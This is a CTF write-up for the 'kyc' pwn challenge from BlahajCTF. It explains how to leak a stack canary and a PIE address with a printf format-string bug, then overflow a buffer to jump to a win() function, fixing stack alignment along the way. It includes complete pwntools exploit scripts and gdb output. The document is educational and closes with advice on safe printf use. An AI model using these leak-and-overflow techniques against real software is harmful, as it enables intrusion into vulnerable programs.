---
title: kyc
tag: Pwn · BlahajCTF
summary: my first writeup! a ret2win challenge with ASLR and canary enabled, with stack alignment thrown in at the end for a bit of fun.
---

## Foreword

welcome to my first writeup! i finally understand how to defeat ASLR and also about stack alignment after struggling with it for a week, and thought it was worth documenting.

i actually really wanted to play BlahajCTF Quals this year because it was no AI, but unfortunately i chose to run a half marathon at 4am that morning because my friends and I no balls-ed each other into signing up. (never again, unless...)

tldr got home and napped abit and did other stuff instead of locking in to play Blahaj. but looking at how long it took me to solve this chall idt i would have done much during Blahaj LOL

however before the time was up I decided to archive the pwn challenges so i could try them offline in my own free time. 

this article is me word dumping my understanding of the first challenge I attempted from the pack, kyc. 

it's a ret2win challenge with ASLR and Canary enabled, with Stack Alignment thrown in at the end for a little bit of fun. 

here's a simplified summary of what i did and then the detailed, more technical lengthy writeup below:

```Summary
[IDA to find relative offset of main. Plus location of canary and input buffer] 
					|
					V
[leak first 50 slots using %x$p, x = 1-50. find leak that gives canary and mem addr of main]
					|
					V
[calculate PIE base (elf.address) = main mem addr (leak) - main offset (IDA)]
					|
					V
[construct payload = b'A'*104 + canary + b'B'*8 + p64(elf.sym.win + 1) and send to binary (+1 for stack alignment issues at call _system)]
					|
					V
	[using the shell, cat flag.txt (i dont have connection to server)]
```

---
## Technical Writeup

I'm gonna start rambling here so if you stick all the way until the end big thank you for reading my yap :D

### First look

Starting off we run the binary to take a look at the flow:

```
└─$ ./kyc         
Welcome to your new Claude Max 20x subscription! Before we activate your subscription, we need to verify some details.
Could you provide us with your name?
asd
Thank you asd
!
Now, please enter your age. According to Claude's consumer terms and conditions, you have to be at least 18 years of age to use Claude.20
Welcome to Claude! 
```

We are asked for user input twice, once to provide our name and once for our age. After which, the binary either welcomes us to Claude or tells us we are too young.

We use `file` to look at what kind of binary we are dealing with:

```
└─$ file kyc
kyc: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=1296cb399ed18607f2071056886426fcc0cb2e67, for GNU/Linux 3.2.0, not stripped
```

This tells us that the binary is a 64 bit x86-64 ELF.

We then use `checksec` in `pwndbg` to check for relevant stack protections:

```
Arch:     amd64
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
Stripped:   No
```

This tells us we have PIE and Canary present.

Address-Space Layout Randomization (ASLR) is an operating system security feature that loads a program's memory regions at random addresses on every run. Normally, the binary's own code sits at a fixed address, so only the stack and libc (system dependencies) move. PIE (Position Independent Executable) makes the binary itself relocatable, so its code including `win` also lands at a random address each run. This means we cannot hardcode `win`'s address and need to defeat ASLR first.

A stack canary is a compiler inserted secret value placed before the saved return address on the stack. If a buffer overflow overwrites it, the program detects this tampering and crashes before it jumps to an attacker controlled address.

Now using IDA to [disassemble](#disasm:kyc) the binary, we can see that the `main` function starts at the offset 0x130F and calls 2 functions, `setup` and `kyc`. `setup` is standard across pwn challenges and looks benign so we can ignore that. Besides, the challenge is also called kyc, hinting for us to scope in to the `kyc` function.

![main](images/main.png)

![table](images/table.png)

Additionally, we also have a `win` function at 0x11FA, which is never called by the other functions. But it opens up a shell for us to navigate to the `flag.txt` file on the server to display the flag.

![win](images/win.png)

Looking at the big picture, this seems to be an ordinary ret2win challenge. Except that we need to defeat ASLR first somehow. 

------
### IDA and Shape of Payload

Looking at `kyc`, we have this [big graph](#disasm:kyc:kyc).

![kyc](images/kyc.png)

Essentially in `kyc`, the program asks us for our name, returns it to us in a statement, and then does an age check, printing us different statements depending on whether we are above or below the age limit. After that, the two paths converge again and then diverge based on whether the canary check fails.

At the top of `kyc`, we see the location of our input buffer and canary being initialized.

```kyc
public kyc
kyc proc near

s= byte ptr -70h
var_8= qword ptr -8

...

mov     rax, fs:28h
mov     [rbp+var_8], rax  ; Canary is at [rbp+var_8]

...

lea     rax, [rbp+s].     ; Input buffer is at [rbp+s]
mov     rdi, rax          ; rdi takes first argument of fgets.
call    _fgets

(Assembly debloated abit for better readability)
```

`fgets` looks at `rdi` and treats it as the address that the input bytes should go to. So because effective address of `rbp+s` is loaded into `rax`, which is then moved to `rdi`, `fgets` call will result in input being written to the `[rbp+s]` buffer.

Our canary's location is thus at `rbp-8h` and input buffer location is at `rbp-70h`. 

We can thus start drafting the shape of our payload. 

Take canary location and subtract input buffer location, which gives us `0x68` or `104` bytes of padding. After that, we have 8 bytes of our canary, after which we will land at `rbp`. After that we need 8 more bytes of padding to reach `rbp+8h` which is where the saved return address that `rip` retrieves lies. We overwrite this to the memory address of `win`, so that when `kyc` attempts to return back to `main`, the computer jumps to `win` instead. 

This will look something like this:

```
payload = b'A'*104 + canary + b'B'*8 + winMemoryAddr
```

---
### More IDA 

Looking deeper into `kyc`, we see that there are 2 calls for `fgets`, which aligns with the two inputs the binary asks us for (our name and our age).

```kyc
public kyc
...
lea     rax, large cs:2088h ; "Could you provide us with your name?"
call    _fgets
lea     rax, [rbp+s]
mov     rdi, rax        ; format
call    _printf

...

lea     rax, large cs:20C0h ; "Now, please enter your age. According t"...
lea     rax, [rbp+s]
mov     rdi, rax        ; s
call    _fgets
...
lea     rax, [rbp+s]
mov     rdi, rax        ; nptr
call    _atoi
...

(Assembly debloated abit for better readability)
```

In x86-64 Assembly, `printf` and `atoi` both take in `rdi` as their first argument. And in both instances, `rdi` points to `[rbp+s]`, which we can write into using `fgets`. 
 
We can now use this knowledge that `printf` is vulnerable and that we control it to map out the first 50 stack slots until we find information that's useful to us. In this case it would be the 8 byte value of the canary and the memory address of main, to help us calculate our PIE base. This is so we can get the runtime memory address of win() to place inside `rip`.

```
PIE Base = main Memory Address (from leak) - main Offset (from IDA)
```

```
win Memory Address = PIE Base + win Offset (from IDA)
```

---
### Leaking Main and Canary

We can proceed to leak stack slots using a format string leak, which is when user controlled input is passed directly to the format string to functions like `printf` and its other variants, like `fprintf`, `dprintf`, `snprintf`, `vfprintf`, etc. 

Since we control the format, we can use specifiers such as `%p` to leak stack slots. Here, `%n$p` leaks the `n`th slot that `printf` reads.

```
Could you provide us with your name?
%21$p.%22$p.%23$p
Thank you 0x555555557327.0x2aaaab2aae08.0x2aaaab32ef77
!
```

This leaks slot number 21, 22 and 23.

Even though the canary itself and ASLR changes the address we get from leaking the slots every run, the slots that leak these values do not. Meaning that once we find these slots, we can use them in a script to dynamically defeat ASLR.

By trial and error, we leak a range of slots until we find slots 41 and 45, which contain the canary and the leak for main's memory address respectively. 

```
Could you provide us with your name?
%41$p.%45$p
Thank you 0xfccc676c71338900.0x55555555730f
```

We can tell that slot 41 returned us the canary since the value is 8 bytes long and ends in a 00. And we can tell that slot 45 returned us the memory address of the main function since it shares the same last 3 nibbles `0x55...30f` with the offset, `0x130f`.

Now that we have these values, we are ready to construct our exploit script!

---
### Exploit Script

We are going to use `pwnlib.tubes` from `pwntools` to communicate with our local binary.

```python
from pwn import *

# Defining context binary
elf = context.binary = ELF('./kyc')
p = process()

# fmtstr leak stack slots 41, 45
p.sendlineafter(b"your name?", b"%41$p.%45$p")
p.recvuntil(b"Thank you ")
leak = p.recvuntil(b"!", drop=True)

# Splitting our leak into canary and main leak
canary, main_leak = [int(x, 16) for x in leak.split(b".")]

# Calculating PIE base
elf.address = main_leak - elf.sym.main

# Payload construction
payload = b"A"*104
payload += p64(canary)
payload += b"B"*8
payload += p64(elf.sym.win)

p.sendlineafter(b"to use Claude.", payload)

# Lets us interact with the /bin/sh spawned by win()
p.interactive()
```

```
[+] Starting local process '/home/aaa/Desktop/blahaj26/pwn/kyc/kyc': pid 1780309
[*] Switching to interactive mode
You are too young to use Claude! Get out![*] Got EOF while reading in interactive
```

We get this error now, so lets attach `gdb` right before sending the crashing payload to take a look at the faulting instruction.

---
### Troubleshooting The Crash

```python
from pwn import *

...

# Attach gdb right before crashing input and run until process crashes
gdb.attach(p, gdbscript='continue')

# Payload construction
payload = b"A"*104
payload += p64(canary)
payload += b"B"*8
payload += p64(elf.sym.win)

p.sendlineafter(b"to use Claude.", payload)

# Lets us interact with the /bin/sh spawned by win()
p.interactive()
```

When we run this script, we can use `x/i $pc` to print the exact instruction that faulted.

```
Program received signal SIGSEGV, Segmentation fault.
(gdb) x/i $pc
=> 0x7f591e418785:     movaps %xmm1,(%rsp)
```

To which we might be wondering what the hell this means. A quick Google search reveals that a segmentation fault on this exact instruction occurs because the stack pointer `%rsp` is not 16 byte aligned, essentially meaning it crashes because `rsp % 16 != 0`.

But where did this happen? Let's take a look to see if we even managed to land inside `win()` using our payload:

```
(gdb) bt
#0 0x00007f591e418785 in ?? () from /usr/lib/x86_64-linux-gnu/libc.so.6
#1 0x0000557afbf4b20d in win ()
...
```

The above means that we were able to jump into `win()`, and that our crash comes from after that. Taking a look back at the code in `win()`, we see that the only other thing in `win()` that could crash on us is the line `call _system`.

This means to say that at the line `call _system`, our stack is not aligned (`rsp % 16 != 0`).

To check exactly what `rsp` is at the point of crashing, we can use `gdb` again with the command `p/x (long)$rsp & 0xf`. Getting a `0x0` response will tell us that the stack is aligned (`rsp % 16 = 0`) and getting a `0x8` response will tell us that the stack is misaligned by 8 bytes.

```
(gdb) p/x (long)$rsp & 0xf
$1 = 0x8
```

Aha, so now we know that our stack is off by 8 bytes, causing this misalignment. After doing a bit more research, I found out that there was a line in `win()` causing the issue, which was an unsuspecting `push rbp` instruction.

When a function is called normally, the `call` instruction pushes an 8 byte return address. The function's first instruction `push rbp` also pushes another 8 bytes, which means 16 bytes is pushed in total. The stack stays aligned and doesn't crash the program on the `movaps` instruction.

However in our case, we don't call `win`, jumping into it by overwriting the return address of the `kyc` function instead. The 8 byte return address push for `win()` never happens, and only `push rbp` runs once we land in the function, so the stack ends 8 bytes off.

---
### Fixing Stack Alignment

Thus, fixing stack alignment in our case is super easy. All we need to do is to skip the offending `push rbp` instruction that throws our stack into misalignment!

We can do this by just adding 1 to the return address we are jumping to:

```python
from pwn import *

...

# Payload construction
payload = b"A"*104
payload += p64(canary)
payload += b"B"*8
payload += p64(elf.sym.win + 1) # FIX IS AT THIS LINE

p.sendlineafter(b"to use Claude.", payload)

# Lets us interact with the /bin/sh spawned by win()
p.interactive()
```

And now when we run the solve script, we land ourselves a shell that we can use to explore the server to find the `flag.txt` file. Unfortunately only managed to do this after Blahaj ended, so no chance to get the server side flag.

```bash
[*] Switching to interactive mode
You are too young to use Claude! Get out!$ ls
dist.tar      pwn
kyc           solve.py
```

Also this script runs locally, but to convert it into a script usable to reach the server just change it to this. It's essentially changing from `process` to `remote`.

---
### Final Solve Script

```python
from pwn import *

# Defining context binary
elf = context.binary = ELF('./kyc')

r = remote("blahaj.idk.com", 1337) # Obv not real idk the domain and port

# fmtstr leak stack slots 41, 45
r.sendlineafter(b"your name?", b"%41$p.%45$p")
r.recvuntil(b"Thank you ")
leak = r.recvuntil(b"!", drop=True)

# Splitting our leak into canary and main leak
canary, main_leak = [int(x, 16) for x in leak.split(b".")]

# Calculating PIE base
elf.address = main_leak - elf.sym.main

# Payload construction
payload = b"A"*104
payload += p64(canary)
payload += b"B"*8
payload += p64(elf.sym.win + 1)

r.sendlineafter(b"to use Claude.", payload)

# Lets us interact with the /bin/sh spawned by win()
r.interactive()
```

```bash
cat flag.txt
blahaj{example_flag_idk_676767}
```

---
### Epilogue

damn that was a whole lot of yap. and i finally managed to bypass a 20 year old security mitigation :D 

TIL how to defeat ASLR and obtain canary with a fmtstr leak and that stack alignment needs to be taken into consideration when performing ret2win. and also, keep your printfs safe [printf("%s", buf), not printf(buf)].

if you made it to the end thanks for reading! this will be the first of many more to come, it was quite fun to document the process and have something tangible produced at the end of this challenge.
